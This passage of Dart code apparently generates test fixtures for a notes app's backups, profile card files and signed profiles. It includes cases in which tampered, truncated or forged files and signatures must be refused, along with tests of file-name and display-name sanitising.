    final water = notes.capture('Water', place: health.id);
    Routines(ada).spawn(
      water.id,
      Schedule(
        start: Day(2025, 12, 1),
        times: [ClockTime(8, 0)],
        rule: Recurrence.parse('FREQ=DAILY'),
      ),
    );
    Routines(ada).spawn(
      water.id,
      Schedule(start: Day(2026, 2, 1), times: [ClockTime(9, 30)]),
    );
    final bag = notes.capture('Bag\nShoes\nBottle', place: running.id);
    Checklists(ada).make(bag.id);
    final laps = notes.capture('Laps', place: running.id);
    Tallies(ada).addField(laps.id, name: 'Laps', target: 10);
    final training = notes.capture('Training', place: running.id);
    Sessions(ada).spawn(
      training.id,
      Schedule(
        start: Day(2025, 12, 1),
        times: [ClockTime(7, 0)],
        rule: Recurrence.parse('FREQ=WEEKLY;BYDAY=MO'),
      ),
      pool: [laps.id],
      count: 1,
      rule: SessionRule.least,
    );
    final route = notes.capture(
      'Route',
      place: running.id,
      photos: [_photo(51)],
      recordings: [
        Uint8List.fromList(List.generate(100000, (i) => (i * 11 + 5) & 0xff)),
      ],
    );
    final media = notes.byId(route.id)!;
    final photo = media.photos.single;
    final recording = media.recordings.single;
    // Texts beside the files, as versions before obf-1234 kept them.
    ada
      ..append(route.id, NoteKeys.ocr(photo), 'Park map')
      ..append(route.id, NoteKeys.transcript(recording), 'Turn left');
    final bike = notes.capture('Fix the bike', place: health.id);
    Frogs(ada).spawn(bike.id);
    final old = notes.capture('Old list', place: office.id);
    notes.trash(old.id);
    final vet = notes.capture('Call the vet').id;
    // Her own card Account and one she keeps not Mine, each with its
    // Transactions, one of them removed (obf-1383).
    final accounts = AccountNotes(ada);
    final visa = notes.capture('Visa', place: office.id).id;
    accounts
      ..make(visa, 'EUR')
      ..setCard(
        visa,
        number: '4111 1111 1111 1111',
        expiry: '05/27',
        nameOnCard: 'ADA LOVELACE',
        code: '737',
      )
      ..add(
        visa,
        date: Day(2026, 1, 2),
        amount: -1250,
        payee: 'Bakery',
        category: 'Food',
        text: 'Bread',
      )
      ..add(visa, date: Day(2026, 1, 2), amount: 250000, payee: 'Employer');
    final gone = accounts.add(visa, date: Day(2026, 1, 3), amount: -100);
    accounts.trashTransaction(gone.id);
    // The columns of its statements, taken back with it (obf-1391).
    final columns = ImportColumns.of(
      date: 'Buchungstag',
      amount: 'Betrag',
      payeeOut: 'Empfänger',
      text: ['Verwendungszweck'],
    );
    AccountStatements(ada).setImportColumns(visa, columns);
    final giro = notes.capture('Giro', place: office.id).id;
    accounts
      ..make(giro, 'EUR')
      ..setMine(giro, false)
      ..add(giro, date: Day(2026, 1, 5), amount: 5000, payee: 'Refund');
    // Anna, who holds the Giro: a Person with her fields and a birthday
    // without its year (obf-1382).
    final persons = PersonNotes(ada);
    final anna = persons.add('Anna Weber', place: office.id);
    persons
      ..setText(anna, PersonKeys.givenName, 'Anna')
      ..setText(anna, PersonKeys.familyName, 'Weber')
      ..setPhones(anna, const [
        PersonPhone(label: 'mobile', number: '0171 5550199'),
      ])
      ..setEmails(anna, const [
        PersonEmail(label: 'work', address: 'anna@example.org'),
      ])
      ..setBirthday(anna, Birthday.parse('--04-12'));
    Relations(ada)
        .relate(anna, giro, RelationKinds.holds, note: 'Joint account');
    // Bert, a Person once and a Plain Note now, his fields unseen, and
    // Relations of other kinds with a note, to and from Anna, all taken
    // back with her birthday Routine and its mark (obf-1390).
    final bert = notes.capture('Bert', place: office.id).id;
    persons
      ..make(bert)
      ..setText(bert, PersonKeys.givenName, 'Bert')
      ..toPlain(bert);
    Relations(ada)
      ..relate(anna, bert, RelationKinds.related, note: 'Her cousin')
      ..relate(vet, anna, RelationKinds.about, note: 'Her cat');
    // The Route, the vet and the bike parts of the Training in an order
    // set by hand, the bike not taken back; Bert's Amend links to the vet
    // and to the bike (obf-1391).
    final parts = Relations(ada);
    for (final part in [route.id, vet, bike.id]) {
      parts.relate(part, training.id, RelationKinds.partOf);
    }
    parts.orderParts(training.id, [vet, bike.id, route.id]);
    final toVet = AppLink(AppLinkKind.note, vet).url;
    final toBike = AppLink(AppLinkKind.note, bike.id).url;
    notes.amend(
      bert,
      'Ask [the vet]($toVet) about [the bike]($toBike)',
      format: TextFormats.markdown,
    );
    ada
      ..setAreaOrder([office.id, health.id])
      ..applyProfileDefaults(name: 'Ada');
    const passphrase = 'Notizen zurück, bitte';
    final code = await setUpBackups(
      ada,
      passphrase,
      kdf: const BackupKdf(memory: 64, iterations: 1),
    );
    final made = DateTime.utc(2026, 1, 10, 12);
    _held = made;
    secretBytes = _counted(7000);
    final file = '${out.path}/backup.$backupExtension';
    await writeBackup(ada, file);
    final there = ada.packOfEverything();

    // A day later the photo and the recording are gone here.
    final opened = DateTime.utc(2026, 1, 11, 18);
    _held = opened;
    notes
      ..removePhoto(route.id, photo)
      ..removeRecording(route.id, recording);
    _writeDevice(ada, out, 'device');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert({'device': _keySettings(ada)})}\n',
    );

    final header = readBackupHeader(file);
    if (header == null) throw StateError('the notes fixture has no header');
    final key = await unlockBackup(header, passphrase: passphrase);
    final byCode = await unlockBackup(header, recoveryCode: code);
    if (key == null || byCode == null || hex(key) != hex(byCode)) {
      throw StateError('the notes fixture does not open');
    }
    final backup = await openBackupNotes(ada, file, key);
    Object? item(PackItem i) => {
      'key': i.key,
      'kind': i.kind.name,
      'note': i.note,
      'index': i.index,
      'size': i.size,
      'children': [for (final c in i.children) item(c)],
    };
    final tree = [for (final i in backup.pack.tree()) item(i)];
    if (jsonEncode(tree) !=
            jsonEncode([for (final i in there.pack.tree()) item(i)]) ||
        jsonEncode(backup.trashed.toList()) !=
            jsonEncode(there.trashed.toList())) {
      throw StateError('the notes fixture reads otherwise than its Device');
    }
    // Her Health a locked Area closed on this Device: none of it shows.
    final shut = await openBackupNotes(ada, file, key, closed: {health.id});
    final closed = {
      'areas': [health.id],
      'tree': [for (final i in shut.pack.tree()) item(i)],
      'trashed': shut.trashed.toList()..sort(),
      'leftOut': shut.leftOut.toList()..sort(),
      'texts': [for (final n in shut.pack.notes) n.text],
    };
    List<String> sorted(Iterable<String> keys) => keys.toList()..sort();
    final texts = [for (final n in backup.pack.notes) n.text];
    final picked = [
      for (final text in [
        'Training',
        'Route',
        'Old list',
        'Call the vet',
        'Visa',
        'Giro',
        'Anna Weber',
        'Bert',
      ])
        texts.indexOf(text),
    ];
    var ticks = backup.pack.backupTicks();
    for (final i in picked) {
      ticks = backup.pack.tick(ticks, PackItemKeys.note(i), true);
    }
    var ids = 0x1300;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    final mark = ada.currentSeq();
    final added = await addBackupNotes(
      ada,
      backup,
      ticks,
      wallClock: wall,
      suffix: 'Backup',
      noArea: 'From a Backup',
    );
    _writeAfter(ada, mark, File('${out.path}/added.jsonl'));
    // Her Accounts as they were: Mine as before, card and Transactions.
    final taken = {
      for (final text in ['Visa', 'Giro'])
        text: _takenAccountOf(ada, _newestNote(ada, text) ?? ''),
    };
    // Anna as she was: a Person with her fields, holding the Giro.
    final back = _newestNote(ada, 'Anna Weber') ?? '';
    final held = _newestNote(ada, 'Giro') ?? '';
    final person = {
      'kind': NoteKinds(ada).of(back).name,
      'fields': [
        for (final key in PersonKeys.all)
          if (ada.current(back, key) case final value?) [key, value],
      ],
      'holders': [for (final h in AccountNotes(ada).holdersOf(held)) h.name],
      // Her birthday Routine marked, on her birthday (obf-1390).
      'birthdayRoutines': [
        for (final r in Routines(ada).ofNote(back))
          if (ada.current(r.id, RoutineKeys.birthday) case final mark?)
            [
              mark,
              '${r.schedule.start}',
              r.schedule.times.join(','),
              r.schedule.rule?.format(),
            ],
      ],
      // Bert's fields unseen on his Plain Note (obf-1390).
      'once': switch (_newestNote(ada, 'Bert')) {
        final once? => {
          'kind': NoteKinds(ada).of(once).name,
          'fields': [
            for (final key in PersonKeys.all)
              if (ada.current(once, key) case final value?) [key, value],
          ],
        },
        null => null,
      },
      // The Relations the copies hold, each to a copy (obf-1390).
      'relations': {
        for (final text in ['Anna Weber', 'Bert', 'Call the vet'])
          text: [
            for (final r in Relations(ada).heldBy(_newestNote(ada, text) ?? ''))
              [r.kind, r.note, r.target],
          ],
      },
    };
    // The Training's parts in their order by the copies, the bike left
    // out, and Bert's Amend linking to the vet's copy and to the bike as
    // before (obf-1391).
    final copiedTraining = _newestNote(ada, 'Training') ?? '';
    final copiedBert = _newestNote(ada, 'Bert') ?? '';
    final whole = {
      'partsOrder': Relations(ada).partsOrderOf(copiedTraining),
      'parts': [
        for (final p in Relations(ada).partsOf(copiedTraining)) p.other.id,
      ],
      'sections': [for (final s in notes.sections(copiedBert)) s.text],
    };

    // Refused as restoring refuses, each file made from the Backup.
    final bytes = File(file).readAsBytesSync();
    final line = utf8.decode(header.line);
    final variants = {
      'later': [
        ...utf8.encode('{"format":2,${line.substring(1)}'),
        ...bytes.sublist(header.line.length),
      ],
      'flipped': Uint8List.fromList(bytes)..[bytes.length - 1] ^= 1,
      'cut': bytes.sublist(0, bytes.length - 3),
      'none': utf8.encode('no Backup\n'),
    };
    Future<String> refusal(String path, Uint8List key) async {
      try {
        await openBackupNotes(ada, path, key);
        return 'opened';
      } on BackupException catch (e) {
        return e.problem.name;
      }
    }

    final refused = <String, String>{
      'wrongKey': await refusal(file, Uint8List(32)),
    };
    for (final MapEntry(key: what, value: changed) in variants.entries) {
      final path = '${work.path}/$what.$backupExtension';
      File(path).writeAsBytesSync(changed);
      refused[what] = await refusal(path, key);
    }
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'passphrase': passphrase,
        'recoveryCode': code,
        'backupKey': hex(key),
        'created': backup.created.toIso8601String(),
        'opened': opened.toIso8601String(),
        'tree': tree,
        'trashed': backup.trashed.toList()..sort(),
        'closed': closed,
        'areas': [for (final a in backup.pack.areas) a.name],
        'texts': texts,
        'start': sorted(backup.pack.backupTicks()),
        'picked': picked,
        'ticks': sorted(ticks),
        'size': backup.pack.size(ticks),
        'added': {'areas': added.areas, 'notes': added.notes},
        'accounts': taken,
        'person': person,
        'whole': whole,
        'areaNames': {for (final a in Places(ada).areas()) a.id: a.name},
        'blobs': heldBlobs(ada),
        'refused': refused,
      })}\n',
    );
  } finally {
    secretBytes = keep;
    _held = null;
    work.deleteSync(recursive: true);
    ada.close();
  }
}

/// Profile card files (#144): Ada (the writer's key) with a picture
/// makes her card file and the one answering another, Ben (the joiner's
/// key) his answering hers; the file names of a few names; then Ben opens
/// files in turn, none, of another type, changed, of later formats, hers
/// through a messenger, with `format` 1 written out, the QR's card after
/// it, his own, and hers after he blocked her, and Ada his answer. The
/// id maker is put back after, so the fixtures after this one keep their
/// ids.
void _cardFilesFixture(Directory root) {
  final dir = Directory('${root.path}/cards');
  DateTime clock() => DateTime.utc(2026, 3, 1, 9);
  final idMaker = Store.idMaker;
  var ids = 0;
  Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
  final ada = Store.inMemory(
    clock: clock,
    newKey: () => SigningKey.fromSeed(_seed),
  );
  final ben = Store.inMemory(
    clock: clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  );
  try {
    ada
      ..applyProfileDefaults(name: 'Ada')
      ..setOwnProfilePicture(
        makeProfilePicture(_gradient(320, 240), left: 40, top: 0, size: 240),
      );
    ben.applyProfileDefaults(name: 'Ben');
    Map<String, String> settings(Store store) => {
      for (final (key, value) in store.localSettingsWithPrefix('profile'))
        key: value,
    };
    final makerSettings = settings(ada);
    final receiverSettings = settings(ben);
    final file = ada.profileCardFile()!;
    final back = ada.profileCardFile(back: true)!;
    final answer = ben.profileCardFile(back: true)!;
    final adaId = ada.ownProfile!.id;
    final json = jsonDecode(utf8.decode(file)) as Map<String, Object?>;
    final card = json['card']! as String;
    final parts = card.split('.');
    final payload = utf8.decode(
      base64Url.decode(base64Url.normalize(parts[0])),
    );
    final flagged = jsonEncode({
      'back': true,
      ...jsonDecode(payload) as Map<String, Object?>,
    });
    final changed =
        '${base64Url.encode(utf8.encode(flagged)).replaceAll('=', '')}'
        '.${parts[1]}';
    List<int> encoded(Map<String, Object?> json) =>
        utf8.encode(jsonEncode(json));

    final steps = <Map<String, Object?>>[];
    void step(String what, Map<String, Object?> op, Store store, Object? out) =>
        steps.add({
          'case': what,
          ...op,
          'out': out,
          'people': _cardPeople(store),
          'keys': {
            for (final (key, value) in store.localSettingsWithPrefix('key:'))
              key: value,
          },
        });
    Map<String, Object?> opened(CardOpened o) => {
      'taken': o.taken.name,
      'id': o.id,
      'offerBack': o.offerBack,
    };
    void open(String what, Store store, List<int> bytes) => step(
      what,
      {
        'store': store == ada ? 'maker' : 'receiver',
        'openFile': base64.encode(bytes),
      },
      store,
      opened(store.openProfileCardFile(bytes)),
    );
    open('no JSON', ben, utf8.encode('hello'));
    open('no type', ben, encoded({'card': card}));
    open(
      'another type',
      ben,
      encoded({'card': card, 'type': 'oldbrainfix-backup'}),
    );
    open(
      'changed after it was signed',
      ben,
      encoded({...json, 'card': changed}),
    );
    for (final format in [2, '1', 1.0, null]) {
      open(
        'format ${jsonEncode(format)}',
        ben,
        encoded({...json, 'format': format}),
      );
    }
    open('through a messenger', ben, file);
    open('format 1 written out', ben, encoded({...json, 'format': 1}));
    final qr = ada.profileCard()!;
    step(
      'the QR\'s card after it',
      {'store': 'receiver', 'open': qr},
      ben,
      opened(ben.openProfileCard(qr)),
    );
    open('his own', ben, answer);
    open('his answer', ada, answer);
    ben.blockPerson(adaId);
    step('blocked', {'store': 'receiver', 'block': adaId}, ben, null);
    open('a blocked person\'s', ben, file);

    const names = [
      'Ada',
      'Ann Berg',
      'a/b\\c:d*e?f"g<h>i|j',
      '  ..Ann..  ',
      '...',
      '',
      '​',
      'con',
      'COM1',
      'Nul .x',
      'COM0',
      'Zoë \u{1F600}',
    ];
    _write(
      File('${dir.path}/card-files.json'),
      '${_json.convert({
        'maker': makerSettings,
        'receiver': receiverSettings,
        'file': utf8.decode(file),
        'back': utf8.decode(back),
        'answer': utf8.decode(answer),
        'names': [
          for (final name in names) [name, profileCardFileName(name)],
        ],
        'steps': steps,
      })}\n',
    );
  } finally {
    ada.close();
    ben.close();
    Store.idMaker = idMaker;
  }
}

/// A Profile as an AXT file (obf-1332, ADR 0088): Ada (the writer's key)
/// with a picture and Ben (the joiner's key), made as for
/// `card-files.json`; the fingerprint of `oldbrainfix.v1.ProfileCard`, her
/// card with the picture and her card answering another, the record of
/// her card in Avro's binary encoding, and the AXT file names of a few
/// names; then Ben reads her AXT file (`tests/axt/profile.axt`, written
/// when it is missing or with `UPDATE_AXT=1`, signed with her AXT key
/// drawn from a counter) and opens its card. The id maker and the secret
/// bytes are put back after, so the fixtures after this one keep theirs.
Future<void> _axtProfileFixture(Directory root) async {
  final dir = Directory('${root.path}/cards');
  DateTime clock() => DateTime.utc(2026, 3, 1, 9);
  final idMaker = Store.idMaker;
  final keep = secretBytes;
  var ids = 0;
  Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
  secretBytes = _counted(8300);
  final ada = Store.inMemory(
    clock: clock,
    newKey: () => SigningKey.fromSeed(_seed),
  );
  final ben = Store.inMemory(
    clock: clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  );
  try {
    ada
      ..applyProfileDefaults(name: 'Ada')
      ..setOwnProfilePicture(
        makeProfilePicture(_gradient(320, 240), left: 40, top: 0, size: 240),
      );
    ben.applyProfileDefaults(name: 'Ben');
    Map<String, String> settings(Store store) => {
      for (final (key, value) in store.localSettingsWithPrefix('profile'))
        key: value,
    };
    final makerSettings = settings(ada);
    final receiverSettings = settings(ben);
    final card = ada.profileCardText()!;
    final back = ada.profileCardText(back: true)!;
    final file = File('$_axtFiles/profile.axt');
    if (Platform.environment['UPDATE_AXT'] == '1' || !file.existsSync()) {
      _writeBytes(file, (await AxtFiles(ada).writeProfile())!);
    }
    final read = await AxtFiles(ben)
        .read(file.readAsBytesSync(), wallClock: (utc) => utc);
    final opened = AxtFiles(ben).openProfiles(read);
    const names = [
      'Ada',
      'Ann Berg',
      'a/b\\c:d*e?f"g<h>i|j',
      '  ..Ann..  ',
      '...',
      '',
      '​',
      'con',
      'COM1',
      'Nul .x',
      'COM0',
      'Zoë \u{1F600}',
    ];
    _write(
      File('${dir.path}/axt-profile.json'),
      '${_json.convert({
        'maker': makerSettings,
        'receiver': receiverSettings,
        'type': AxtTypes.profileCard,
        'fingerprint': axtProfileCardFingerprint,
        'card': card,
        'back': back,
        'record': hex(axtProfileCardBytes(card)),
        'names': [
          for (final name in names) [name, profileAxtFileName(name)],
        ],
        'read': {'sender': read.sender, 'records': read.records.length, 'asks': read.asks, 'profileCards': read.profileCards},
        'opened': [
          for (final o in opened) {'taken': o.taken.name, 'id': o.id, 'offerBack': o.offerBack},
        ],
        'people': _cardPeople(ben),
        'keys': {for (final (key, value) in ben.localSettingsWithPrefix('key:')) key: value},
      })}\n',
    );
  } finally {
    ada.close();
    ben.close();
    Store.idMaker = idMaker;
    secretBytes = keep;
  }
}

void _profilesFixture(Directory root) {
  final dir = Directory('${root.path}/profiles');
  final writer = SigningKey.fromSeed(_seed).publicKey;
  final joiner = SigningKey.fromSeed(_joinerSeed).publicKey;
  const england =
      '\u{1F3F4}\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}\u{E007F}';
  final names = [
    '  Ada  ',
    'Jürgen Müller',
    '李小龍',
    'مريم',
    'Mum 👩\u200D👧 ❤\uFE0F',
    'A\u0000d\u0007a\n\tB\u007F\u0085',
    '\u202EAda\u202C \u2066Bo\u2069\u200E\u200F\u061C',
    '\u200B Ada\u2060\uFEFF\u00AD ',
    'A\u200Bd\u3164a',
    '\u200DAda\u200D',
    'A\u200D d',
    'A\u200D\u200Dd',
    'می\u200Cخواهم',
    '\uFE0FAda',
    '❤\uFE0F\uFE0F',
    'Ada $england',
    'Ada\u{E0041}\u{E0042}',
    '\u{E0001}Ada',
    'x' * 50,
    '😀' * 45,
    '${'a' * 39} bc',
    '${'a' * 39}👩\u200D👧',
    '${'a' * 36}$england',
    '',
    ' \u200B\u202E\n ',
  ];
  final picture = makeProfilePicture(
    _gradient(320, 240),
    left: 40,
    top: 0,
    size: 240,
  )!;
  _writeBytes(File('${dir.path}/picture.jpg'), picture);
  final records = [
    const Profile(id: 'p1', name: 'Ada', version: 1),
    Profile(
      id: '00000000000000000000000000000abc',
      name: 'Jürgen "Jo" Müller 👩\u200D👧',
      picture: Uint8List.fromList([0xFF, 0xD8, 0xFF, 0xD9]),
      version: 7,
    ),
    const Profile(id: 'p2', name: '', version: 2),
  ];
  var ids = 0;
  Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
  final store = Store.inMemory(newKey: () => SigningKey.fromSeed(_seed));
  final own = <Map<String, Object?>>[];
  void step(String what) => own.add({
    'step': what,
    'settings': {
      for (final (key, value) in store.localSettingsWithPrefix('profile'))
        key: value,
    },
    'code': store.ownProfileCode,
  });
  try {
    store.applyProfileDefaults(name: ' Ada’s desk ');
    step('defaults');
    store.applyProfileDefaults(name: 'desk', picture: picture);
    step('new defaults');
    store.renameOwnProfile('\u202EAda\u200B');
    step('renamed');
    store.applyProfileDefaults(name: 'other');
    step('defaults after the rename');
    store.setOwnProfilePicture(null);
    step('placeholder chosen');
  } finally {
    store.close();
  }
  final takes = _profileTakes();
  final fixture = {
    'names': [
      for (final raw in names) {'raw': raw, 'kept': sanitizeProfileName(raw)},
    ],
    'initials': [
      for (final name in [
        'ada lovelace',
        'Ada King Lovelace',
        'Ada',
        '',
        'Élodie',
        '李小龍',
      ])
        {'name': name, 'initials': profileInitials(name)},
    ],
    'colours': [
      for (final id in ['p1', 'p2', '00000000000000000000000000000abc', 'é'])
        {'id': id, 'colour': profileColor(id)},
    ],
    'codes': [
      for (final (id, key) in [
        ('p1', writer),
        ('p1', joiner),
        ('00000000000000000000000000000001', writer),
      ])
        {
          'id': id,
          'key': base64.encode(key),
          'code': profileShortCode(id, key),
        },
    ],
    'records': [
      for (final r in records) {'payload': r.encode()},
    ],
    'refused': [
      'nope',
      '{"id":"","name":"A","version":1}',
      '{"id":"p","name":"A","version":0}',
      '{"id":"p","name":"A","picture":"%%","version":1}',
      '{"id":"p","name":"A","picture":"AQ-_","version":1}',
      '{"id":"p","name":"A","picture":"AQJ=","version":1}',
      '{"id":"p","name":"\\ud800A","version":1}',
    ],
    'own': own,
    'takes': takes,
    'people': _personTakes(),
  };
  _write(File('${dir.path}/profiles.json'), '${_json.convert(fixture)}\n');
}

/// Profiles another of the writer's own Devices (the joiner) sends
/// (#48), each taken by the writer's store as it was before: a Profile
/// named Ada with the joiner's key bound. What became of each, and the
/// own Profile's settings after.
Map<String, Object?> _profileTakes() {
  final writer = SigningKey.fromSeed(_seed);
  final joiner = SigningKey.fromSeed(_joinerSeed);
  final stranger = SigningKey.fromSeed(
    Uint8List.fromList(List<int>.filled(32, 9)),
  );
  var ids = 100;
  Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
  Store open() => Store.inMemory(newKey: () => SigningKey.fromSeed(_seed));
  final base = open();
  final Map<String, String> before;
  final Profile mine;
  final SignedProfile sent;
  try {
    base
      ..applyProfileDefaults(name: 'Desk')
      ..renameOwnProfile('Ada')
      ..takeOwnProfile(null, from: joiner.publicKey);
    before = _profileSettings(base);
    mine = base.ownProfile!;
    sent = base.ownSignedProfile!;
  } finally {
    base.close();
  }
  String record(String id, String name, int version) =>
      Profile(id: id, name: name, version: version).encode();
  Map<String, Object?> signed(
    SigningKey by,
    String record, {
    String? first,
    List<ProfileKey>? keys,
    List<ProfileAlias> aliases = const [],
    bool fresh = false,
  }) => SignedProfile(
    record: record,
    signer: by.publicBase64,
    sig: by.sign(profileRecordBytes(record)),
    first: first ?? by.publicBase64,
    keys: keys ?? const [],
    aliases: aliases,
    fresh: fresh,
  ).toJson();
  const other = '000000000000000000000000000000f1';
  final cases = <String, Object?>{
    'newer, from a bound key': signed(
      joiner,
      record(mine.id, 'Ada Lovelace', mine.version + 1),
      first: sent.first,
      keys: sent.keys,
    ),
    'older': signed(
      joiner,
      record(mine.id, 'Ada at first', 1),
      first: sent.first,
      keys: sent.keys,
    ),
    'signed by a key not bound': signed(
      stranger,
      record(mine.id, 'Mallory', mine.version + 5),
      first: sent.first,
      keys: sent.keys,
    ),
    'a key bound by itself': signed(
      stranger,
      record(mine.id, 'Mallory', mine.version + 5),
      first: sent.first,
      keys: [
        ...sent.keys,
        ProfileKey(
          key: stranger.publicBase64,
          by: stranger.publicBase64,
          sig: stranger.sign(profileKeyBytes(mine.id, stranger.publicBase64)),
        ),
      ],
    ),
    'a copied id': signed(stranger, record(mine.id, 'Mallory', 9)),
    'the record changed after signing': {
      ...signed(
        joiner,
        record(mine.id, 'Ada', mine.version + 1),
        first: sent.first,
        keys: sent.keys,
      ),
      'record': record(mine.id, 'Mallory', mine.version + 1),
    },
    'another, named by the user': signed(joiner, record(other, 'Ada L.', 3)),
    'another, with the defaults': signed(
      joiner,
      record(other, 'Pixel 7', 1),
      fresh: true,
    ),
    'another, naming this one its alias': signed(
      joiner,
      record(other, 'Ada L.', 3),
      aliases: [
        ProfileAlias(
          alias: mine.id,
          to: other,
          by: joiner.publicBase64,
          sig: joiner.sign(profileAliasBytes(mine.id, other)),
        ),
      ],
    ),
  };
  final out = <Map<String, Object?>>[];
  for (final MapEntry(key: what, value: profile) in cases.entries) {
    final store = open();
    try {
      before.forEach(store.setLocalSetting);
      final taken = store.takeOwnProfile(profile, from: joiner.publicKey);
      out.add({
        'case': what,
        'profile': profile,
        'taken': taken.name,
        'settings': _profileSettings(store),
      });
    } finally {
      store.close();
    }
  }
  if (out.map((c) => c['taken']).toSet().length != ProfileTaken.values.length) {
    throw StateError('the profile takes do not cover every outcome');
  }
  return {
    'writer': writer.publicBase64,
    'from': joiner.publicBase64,
    'before': before,
    'cases': out,
  };
}

/// Profiles of other people (#50), each taken by a store that keeps
/// Ben's Profile (first key the joiner's) and Cat's (first key the
/// second key) as they were before: what became of each, the signed
/// Profiles kept after, and the ids Ben's and Cat's stand for then.
Map<String, Object?> _personTakes() {
  final writer = SigningKey.fromSeed(_seed);
  final joiner = SigningKey.fromSeed(_joinerSeed);
  final second = SigningKey.fromSeed(
    Uint8List.fromList(List<int>.filled(32, 7)),
  );
  final stranger = SigningKey.fromSeed(
    Uint8List.fromList(List<int>.filled(32, 9)),
  );
  const ben = '000000000000000000000000000000b1';
  const cat = '000000000000000000000000000000c1';
  const other = '000000000000000000000000000000d1';
  const mallory = '000000000000000000000000000000e1';
  String record(String id, String name, int version) =>
      Profile(id: id, name: name, version: version).encode();
  ProfileKey bind(SigningKey by, SigningKey key, String id) => ProfileKey(
    key: key.publicBase64,
    by: by.publicBase64,
    sig: by.sign(profileKeyBytes(id, key.publicBase64)),
  );
  Map<String, Object?> signed(
    SigningKey by,
    String record, {
    SigningKey? first,
    List<ProfileKey> keys = const [],
    List<ProfileAlias> aliases = const [],
  }) => SignedProfile(
    record: record,
    signer: by.publicBase64,
    sig: by.sign(profileRecordBytes(record)),
    first: (first ?? by).publicBase64,
    keys: keys,
    aliases: aliases,
  ).toJson();
  final held = signed(joiner, record(ben, 'Ben', 2));
  final heldCat = signed(second, record(cat, 'Cat', 1));
  final cases = <String, Object?>{
    'first sight of another': signed(stranger, record(other, 'Dan', 1)),
    'newer, from the first key': signed(joiner, record(ben, 'Benjamin', 3)),
    'older': signed(joiner, record(ben, 'Benny', 1)),
    'newer, from a key a bound key joined': signed(
      second,
      record(ben, 'Ben B.', 3),
      first: joiner,
      keys: [bind(joiner, second, ben)],
    ),
    'signed by a key not bound': signed(
      stranger,
      record(ben, 'Mallory', 9),
      first: joiner,
    ),
    'a key bound by itself': signed(
      stranger,
      record(ben, 'Mallory', 9),
      first: joiner,
      keys: [bind(stranger, stranger, ben)],
    ),
    'a copied id': signed(stranger, record(ben, 'Mallory', 9)),
    'the record changed after signing': {
      ...signed(joiner, record(ben, 'Ben', 3)),
      'record': record(ben, 'Mallory', 3),
    },
    'the own Profile': signed(writer, record('own', 'Ada', 5)),
    // Cat's Device took Ben's Profile over: her key joined it, and she
    // gave her own id up with it.
    'an alias made by a key of the Profile given up': signed(
      joiner,
      record(ben, 'Ben', 2),
      keys: [bind(joiner, second, ben)],
      aliases: [
        ProfileAlias(
          alias: cat,
          to: ben,
          by: second.publicBase64,
          sig: second.sign(profileAliasBytes(cat, ben)),
        ),
      ],
    ),
    'an alias made by another key': signed(
      stranger,
      record(mallory, 'Mallory', 1),
      aliases: [
        ProfileAlias(
          alias: ben,
          to: mallory,
          by: stranger.publicBase64,
          sig: stranger.sign(profileAliasBytes(ben, mallory)),
        ),
      ],
    ),
  };
  final out = <Map<String, Object?>>[];
  for (final MapEntry(key: what, value: profile) in cases.entries) {
    final store = Store.inMemory(
      clock: () => DateTime.utc(2026, 3, 1),
      newKey: () => SigningKey.fromSeed(_seed),
    );
    try {
      store
        ..setLocalSetting('profile', record('own', 'Ada', 1))
        ..setLocalSetting('profile:first', writer.publicBase64)
        ..takePerson(held)
        ..takePerson(heldCat);
      final taken = store.takePerson(profile);
      out.add({
        'case': what,
        'profile': profile,
        'taken': taken.name,
        'people': _people(store),
        'resolved': {
          for (final id in [ben, cat]) id: store.resolvePerson(id),
        },
      });
    } finally {
      store.close();
    }
  }
  if (out.map((c) => c['taken']).toSet().length != PersonTaken.values.length) {
    throw StateError('the person takes do not cover every outcome');
  }
  return {
    'held': [held, heldCat],
    'cases': out,
  };
}

/// A [width] × [height] PNG shading from red to blue, made the same way
/// every time.
Uint8List _gradient(int width, int height) {
  final image = img.Image(width: width, height: height);
  for (final p in image) {
    p
      ..r = 255 * (width - p.x) ~/ width
      ..g = 255 * p.y ~/ height
      ..b = 255 * p.x ~/ width;
  }
  return img.encodePng(image);
}

void _writeBytes(File file, List<int> bytes) {
  file.parent.createSync(recursive: true);
  file.writeAsBytesSync(bytes);
}

/// The ARB key of each Starter Set place's translation in the app.
const _starterKeys = {
  'household': 'starterHousehold',
  'kitchen': 'starterKitchen',
  'garden': 'starterGarden',
  'cleaning': 'starterCleaning',
  'work': 'starterWork',
  'meetings': 'starterMeetings',
  'to-sort-out': 'starterToSortOut',
  'car': 'starterCar',
  'service': 'starterService',
  'repairs': 'starterRepairs',
  'health': 'starterHealth',
  'doctor': 'starterDoctor',
  'medication': 'starterMedication',
};

/// The app's words Whisper is told and the Starter Set's names, as the
/// app's [locale] shows them, read from its ARB file.
({List<String> terms, Map<String, String> starters}) _uiTexts(String locale) {
  final arb = jsonDecode(
    File.fromUri(Platform.script.resolve('../../../lib/l10n/app_$locale.arb'))
        .readAsStringSync(),
  ) as Map<String, Object?>;
  String text(String key) => arb[key]! as String;
  return (
    terms: [text('unsorted'), text('routine'), text('agenda')],
    starters: {
      for (final MapEntry(:key, :value) in _starterKeys.entries)
        key: text(value),
    },
  );
}

/// The name [slug] and [name] show under: a Starter Set place's
/// translation in [starters] while it keeps its canonical name, else the
/// name as stored.
String _shownName(Map<String, String> starters, String? slug, String name) {
  if (slug == null) return name;
  final canonical = {
    for (final area in starterSet) ...{
      area.slug: area.name,
      for (final topic in area.topics) topic.slug: topic.name,
    },
  };
  if (canonical[slug] != name) return name;
  return starters[slug] ?? name;
}

/// Boxes in texts (ADR 0035): for each text the boxes found, each text
/// as saved, plain and formatted, with ids from the counted entity ids,
/// the boxes found in the plain one, as it shows and as a Sent Item
/// carries it with every second box ticked on, without ids, and as it
/// reads; offsets counted in code points, so that the cores' UTF-16 and
/// UTF-8 offsets compare.
Map<String, Object?> _textBoxes() {
  String id(String id) => TextBoxes.encodeId(id);
  final tags = String.fromCharCodes([0xE0061, 0xE0062, 0xE0063]);
